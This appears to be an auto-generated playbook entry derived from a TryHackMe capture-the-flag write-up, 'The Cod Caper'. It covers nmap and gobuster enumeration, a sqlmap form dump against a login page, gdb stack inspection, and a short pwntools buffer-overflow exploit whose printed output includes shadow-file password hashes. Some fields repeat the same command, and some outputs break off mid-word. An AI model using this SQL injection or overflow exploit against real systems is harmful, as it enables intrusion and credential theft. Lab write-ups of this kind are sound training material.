# Host Enumeration

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F85FB5BC82C964AD`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/TryHackMe/TheCodCaper/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/TheCodCaper/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

gobuster dir -u {target_ip} -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html

## Concept

gobuster dir -u {target_ip} -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html

## Objective

Reproduce the documented solution for Host Enumeration and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- gobuster
- sqlmap
- gef

## Tools

nmap, gobuster, sqlmap, wget, netcat, python, pwntools, gdb, file, hashcat

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} -oN init.nmap

**Expected:** Starting Nmap 7.91 ( https://nmap.org ) at 2021-03-26 23:04 EDT
Nmap scan report for {target_ip}
Host is up (0.11s latency).
Not shown: 998 closed ports
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 6d:2c:40:1b:6c:15:7c:fc:bf:9b:55:22:61:2a:56:fc (RSA)
|   256 ff:89:32:98:f4:77:9c:09:39:f5:af:4a:4f:08:d6:f5 (ECDSA)
|_  256 89:92:63:e7:1d:2b:3a:af:6c:f9:39:56:5b:55:7e:f9 (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 68.99 seconds

### analysis: gobuster

gobuster dir -u {target_ip} -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html

**Expected:** ===============================================================
Gobuster v3.1.0
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://{target_ip}
[+] Method:                  GET
[+] Threads:                 50
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.1.0
[+] Extensions:              php,txt,html
[+] Timeout:                 10s
===============================================================
2021/03/26 23:10:14 Starting gobuster in directory enumeration mode
===============================================================
/index.html           (Status: 200) [Size: 10918]
/administrator.php    (Status: 200) [Size: 409]  
/server-status        (Status: 403) [Size: 277]  
Progress: 757416 / 882244 (85.85%)              ^C
[!] Keyboard interrupt detected, terminat

### analysis: sqlmap

Putting a ' in the login form gives us this error: You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''''' at line 1 Thus, we know this is using MySQL sqlmap -u http://{target_ip}/administrator.php --forms --dump --dbms=mysql

**Expected:** ___
       __H__
 ___ ___[)]_____ ___ ___  {1.5.3#stable}
|_ -| . [,]     | .'| . |
|___|_  [']_|_|_|__,|  _|
      |_|V...       |_|   http://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 23:36:51 /2021-03-26/

[23:36:51] [INFO] testing connection to the target URL
[23:36:52] [INFO] searching for forms
[#1] form:
POST http://{target_ip}/administrator.php
POST data: username=&password=
do you want to test this form? [Y/n/q] 
> Y
Edit POST data [default: username=&password=] (Warning: blank fields detected): 
do you want to fill blank fields with random values? [Y/n] Y
[23:37:02] [INFO] using '/root/.local/share/sqlmap/output/results-03262021_1137pm.csv' as the CSV results file in multiple targets mode
sqlmap resum

### analysis: gef

1. gdb root 2. disas main 5. r 6. AAAA 7. tele $esp-20 21 (play around with start and stop bounds until you see esp and ebp) 8. The sourcecode tells us that theres a function called shell

Documented artifact:
Dump of assembler code for function main:
   0x08048521 :	lea    ecx,[esp+0x4]
   0x08048525 :	and    esp,0xfffffff0
   0x08048528 :	push   DWORD PTR [ecx-0x4]
   0x0804852b :	push   ebp
   0x0804852c :	mov    ebp,esp
   0x0804852e :	push   ecx
   0x0804852f :	sub    esp,0x4
   0x08048532 :	call   0x8048504 
   0x08048537 :	mov    eax,0x0
   0x0804853c :	add    esp,0x4
   0x0804853f :	pop    ecx
   0x08048540 :	pop    ebp
   0x08048541 :	lea    esp,[ecx-0x4]
   0x08048544 :	ret    
End of assembler dump.

### analysis: gef (command 2)

1. gdb root 2. disas main 5. r 6. AAAA 7. tele $esp-20 21 (play around with start and stop bounds until you see esp and ebp) 8. The sourcecode tells us that theres a function called shell

Documented artifact:
Dump of assembler code for function get_input:
   0x08048504 :	push   ebp
   0x08048505 :	mov    ebp,esp
   0x08048507 :	sub    esp,0x28
   0x0804850a :	sub    esp,0x8
   0x0804850d :	lea    eax,[ebp-0x28]
   0x08048510 :	push   eax
   0x08048511 :	push   0x80485ec
   0x08048516 :	call   0x80483b0 
   0x0804851b :	add    esp,0x10
   0x0804851e :	nop
   0x0804851f :	leave  
   0x08048520 :	ret    
End of assembler dump.

### analysis: gef (command 3)

1. gdb root 2. disas main 5. r 6. AAAA 7. tele $esp-20 21 (play around with start and stop bounds until you see esp and ebp) 8. The sourcecode tells us that theres a function called shell

Documented artifact:
0xffffd1fc│+0x0000: 0x00000002
0xffffd200│+0x0004: 0xffffd220  →  "AAAA"
0xffffd204│+0x0008: 0xf7ffd980  →  0x00000000
0xffffd208│+0x000c: 0xf7e07105  →   add eax, 0x18fefb
0xffffd20c│+0x0010: 0x0804851b  →   add esp, 0x10
0xffffd210│+0x0014: 0x080485ec  →  0x00007325 ("%s"?)	 ← $esp
0xffffd214│+0x0018: 0xffffd220  →  "AAAA"
0xffffd218│+0x001c: 0x08048034  →   push es
0xffffd21c│+0x0020: 0xf7f98a28  →  0x00000000
0xffffd220│+0x0024: "AAAA"
0xffffd224│+0x0028: 0xf7fe4000  →   and al, 0x8
0xffffd228│+0x002c: 0x00000000
0xffffd22c│+0x0030: 0xf7de9c1e  →   add esp, 0x10
0xffffd230│+0x0034: 0xf7f973fc  →  0xf7f98a40  →  0x00000000
0xffffd234│+0x0038: 0xffffffff
0xffffd238│+0x003c: 0x00000000
0xffffd23c│+0x0040: 0x0804859b  →   add edi, 0x1
0xffffd240│+0x0044: 0x00000001
0xffffd244│+0x0048: 0xffffd314  →  0xffffd4a1  →  "/root/Desktop/CTFs/TryHackMe/TheCodCaper/root"
0xffffd248│+0x004c: 0xffffd258  →  0x00000000	 ← $ebp
0xffffd24c│+0x0050: 0x08048537  →   mov eax, 0x0

### analysis: buffer overflow

exploit.py The root hash is $6$rFK4s/vE$zkh2/RBiRZ746OW3/Q/zqTRVfrfYJfFjFc2/q.oYtoF1KglS3YWoExtT3cvA3ml9UtDS8PFzCk902AsWx00Ck.

```python
from pwn import *

e = ELF('./root')
p = process('./root')

offset = 0x50 - 0x24

payload = b'A'*offset
payload += p32(e.sym['shell'])

p.sendline(payload)

p.interactive()
```

**Expected:** root:$6$rFK4s/vE$zkh2/RBiRZ746OW3/Q/zqTRVfrfYJfFjFc2/q.oYtoF1KglS3YWoExtT3cvA3ml9UtDS8PFzCk902AsWx00Ck.:18277:0:99999:7:::
daemon:*:17953:0:99999:7:::
bin:*:17953:0:99999:7:::
sys:*:17953:0:99999:7:::
sync:*:17953:0:99999:7:::
games:*:17953:0:99999:7:::
man:*:17953:0:99999:7:::
lp:*:17953:0:99999:7:::
mail:*:17953:0:99999:7:::
news:*:17953:0:99999:7:::
uucp:*:17953:0:99999:7:::
proxy:*:17953:0:99999:7:::
www-data:*:17953:0:99999:7:::
backup:*:17953:0:99999:7:::
list:*:17953:0:99999:7:::
irc:*:17953:0:99999:7:::
gnats:*:17953:0:99999:7:::
nobody:*:17953:0:99999:7:::
systemd-timesync:*:17953:0:99999:7:::
systemd-network:*:17953:0:99999:7:::
systemd-resolve:*:17953:0:99999:7:::
systemd-bus-proxy:*:17953:0:99999:7:::
syslog:*:17953:0:99999:7:::
_apt:*:17953:0:99999:7:::
messagebus:*:18277:0:99999:7:::
uuidd:*:18277:0:99999:7:::
papa:$1$ORU43el1$tgY7epqx64xDbXvvaSEnu.:18277:0:99999:7:::

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/TryHackMe/TheCodCaper/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/TheCodCaper/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
